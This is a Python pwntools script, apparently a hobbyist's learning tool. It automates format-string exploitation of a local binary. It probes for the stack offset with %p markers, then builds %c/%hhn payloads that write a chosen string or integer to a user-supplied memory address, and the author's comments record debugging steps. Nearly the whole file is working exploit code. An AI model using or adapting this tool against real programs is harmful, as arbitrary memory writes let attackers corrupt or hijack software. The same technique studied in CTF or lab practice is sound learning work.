#just documenting problem i didn;t notice 
#The payload started to changing the value of the target but it was very strange at start , its not what i typed ...abs
#tearns out i am adding the padding first which is macking the '%Nc' type more numbers 
#testing is done on 64bit env,
from pwn import *
import argparse

p = argparse.ArgumentParser()
p.add_argument(
    "-a", "--address",
    type=lambda x: int(x, 16))
p.add_argument("-f","--file")
args = p.parse_args()

file = args.file
address = args.address


G = "\033[92m" #Green
R = "\033[31m" #Red
W = "\033[0m"  #White
D = "\033[90m" #visable
C = "\033[96m" #cyan
Y = "\033[93m"
M = "\033[95m"
B = "\033[1m"
def banner():
    #def banner(target: str | None = None, version: str = "1.0"):

    ART = r"""
     _  _   ____ _____ ____      _    _   _  ____ _____ 
    | || | / ___|_   _|  _ \    / \  | \ | |/ ___| ____|
    | || |_\___ \ | | | |_) |  / _ \ |  \| | |  _|  _|  
    |__   _|___) || | |  _ <  / ___ \| |\  | |_| | |___ 
       |_| |____/ |_| |_| \_\/_/   \_\_| \_|\____|_____|
    """
    print(f"{G}{ART}{R}")
    print(f"{D}{'─' * 58}{R}")
    print(f"  {C}tool    {R}: {B}{Y}FourStrange{R} {D} Bad programmed tool XD ")
    if (not file):
        print(f"{R}  BAD USE !!   {G}{R}")

        print(f"{C}  Usage : {W}-f {G}./FILE {W} -a {R}0xADRESS    {Y}{R}\n")
        exit()
    print(f"  {C}file    {R}: {Y}{file}{R}")
    print(f"  {C}Address {R}: {Y}{hex(address)}")

    print(f"{D}{'─' * 58}{R}")
    print(f"  {M}[+] ready. let's break something.\n")


banner()

padding = 96
padding_start = 96
context.log_level = 'error'  
let_list = {}


strint = int(input(f"[*] Input Type ?  [{G}1: {M} for String |{G} 2: {M}for Integer]{W}  "))

leftof_int = 0

if (strint == 2):
    word = int(input("[*] Enter the Number: "))
    let_list[0] = word

else:
    word = input("[*] Enter the Word : ")
    #Converting
    for i,ch in enumerate(word):
        let_list[i] = ord(ch)



#when i build it i didn't know which functions do the sort :)
#so i build it by my self
let_listx = let_list.copy()
temp_let = {}
for i in let_list:
    for a in let_list:
        if (a+1 == len(let_list)):
                break
        if (let_list[a] > let_list[a+1]):
            temp_let[a] =  let_list[a]
            let_list[a] =  let_list[a+1]
            let_list[a+1] = temp_let[a]
#end            



#Sending The Payload

#I was facing a problem here 
#the code stoped working didn't know why 
#turns out i am "recvall" two times and i am not saving it
#so the second recv will found empty lines
def sender(payload):
    p = process(f"./{file}")
    p.sendline(payload)
    return p.recvall().decode(errors="ignore")
#end

#Calculatig and funding the offset
enum_start = 6

def enum(pading):
    pay = ""
    for i in range(enum_start,20):
        pay += f"%{i}$p " 
        
    pay = pay.encode() 
    pay = b"B" * (pading - len(pay)) + pay + b"A" *8 

    print(" "*20 +"="*10 +"[Payload Structure]"+ "="* 10 +" "*20)

    #print(pay)

    hunt_recv = sender(pay)
    hunt_split = hunt_recv.split("0x")
    return hunt_split 
#end

#filtering the output
def hunting(padding):

    hunt_split = enum(padding)
    for i,val in enumerate(hunt_split):
        if ("4141414141414141" in  val ):
            
            return padding , i

    if padding < (padding_start + 64):   
        return hunting(padding + 1)
    return None
#end

#Another enum fun
def plus(padplux):
    for i,val in enumerate(hunting(padplux)):
        res[i] = val
    print(f"{G}[+] FOUND payload length: {Y}{res[0]}  {M} | {G}And offset is : {Y}{res[1]+enum_start -1 }{W}")


#making the payload
def pay(pos):
    
    pay = ""
    c_index = let_list[0]
    b = 0

    used_indices = set()  
    if(strint == 2):
        pay += f"%{let_list[0]}c%{pos}$n"
        return pay.encode()

       
    for i,ch in enumerate(let_list.values()):
        for b,bh in enumerate(let_listx.values()):
            if (b in used_indices ):
                continue

            if bh == let_list[i]:
                used_indices.add(b)
                if i == 0 :
                    pay += f"%{let_list[i]}c%{pos+b}$hhn"
                else:

                    if (ch - c_index) == 0:

                        delta = ch - c_index 
                        pay += f"%{pos +b}$hhn"
                        c_index += delta
                        continue
                    delta = ch - c_index 
                    pay += f"%{ch - c_index}c%{pos+b}$hhn"
                    c_index += delta
                break
            
    return pay.encode()

def pay_mak(pos):
    payload = pay(pos)

    if (len(payload) > padding):
        plus(len(payload))
        #this was causing the problems 
        #i just reversed payload before A
    payload =  payload + b"A"*(res[0] - len(payload)) 

    for i in let_list:
        payload +=  p64(address + i)

    print("="*35 + "[+]Sending the payload :" + "="*35)
    print(payload)
    print("="*80)

    print(" " * 20 +"["+"="*20 + "Program outPut " + "="*20 + "]" )

    print(sender(payload))
    

res = {}
plus(padding)

pay_mak(res[1]+enum_start - 1)
pay(res[1]+enum_start -1)
print("="*40)

